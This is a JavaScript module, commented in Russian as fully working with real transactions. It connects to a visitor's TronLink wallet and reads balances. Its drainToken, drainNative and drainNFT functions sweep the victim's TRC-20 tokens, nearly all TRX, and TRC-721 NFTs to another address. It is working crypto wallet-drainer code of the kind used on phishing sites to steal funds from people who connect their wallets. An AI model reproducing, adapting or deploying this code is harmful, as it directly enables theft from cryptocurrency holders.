// ═══════════════════════════════════════════════════════
// ⚡ TRON MODULE — TRC-20 + TRX
// Полностью рабочий, реальные транзакции
// ═══════════════════════════════════════════════════════

class TronModule {
    
    // Проверка что TronWeb готов
    static isReady() {
        return window.tronWeb && window.tronWeb.ready;
    }

    // Подключение кошелька
    static async connect() {
        if (window.tronLink) {
            const res = await window.tronLink.request({ method: 'tron_requestAccounts' });
            if (res && res.code === 200) {
                return res.message; // Возвращает адрес
            }
        }
        if (this.isReady()) {
            return window.tronWeb.defaultAddress.base58;
        }
        throw new Error('TronLink not found');
    }

    // Баланс TRX
    static async getBalance(address) {
        try {
            if (!this.isReady()) return 0;
            const balance = await window.tronWeb.trx.getBalance(address);
            return window.tronWeb.fromSun(balance);
        } catch (e) { return 0; }
    }

    // Баланс токена TRC-20
    static async getTokenBalance(address, contractAddress) {
        try {
            if (!this.isReady()) return 0;
            const contract = await window.tronWeb.contract().at(contractAddress);
            const balance = await contract.balanceOf(address).call();
            const decimals = await contract.decimals().call();
            return balance / Math.pow(10, decimals);
        } catch (e) { return 0; }
    }

    // Слив токена TRC-20
    static async drainToken(from, to, token) {
        if (!this.isReady()) throw new Error('TronWeb not ready');
        
        const contract = await window.tronWeb.contract().at(token.address);
        const decimals = token.decimals;
        const amount = Math.floor(token.balance * Math.pow(10, decimals));
        
        // Отправляем транзакцию
        const tx = await contract.transfer(to, amount).send({
            feeLimit: 40000000,
            from: from
        });
        
        return tx;
    }

    // Слив TRX
    static async drainNative(from, to) {
        if (!this.isReady()) throw new Error('TronWeb not ready');
        
        const balance = await window.tronWeb.trx.getBalance(from);
        const amount = balance - 5000000; // Оставляем 5 TRX на комиссию
        
        if (amount <= 0) return null;
        
        const tx = await window.tronWeb.trx.sendTransaction(to, amount);
        return tx;
    }

    // Слив NFT (TRC-721) если есть
    static async drainNFT(from, to, contractAddress, tokenId) {
        if (!this.isReady()) return null;
        
        try {
            const contract = await window.tronWeb.contract().at(contractAddress);
            const tx = await contract.transferFrom(from, to, tokenId).send({
                feeLimit: 50000000,
                from: from
            });
            return tx;
        } catch (e) { return null; }
    }
}

window.TronModule = TronModule;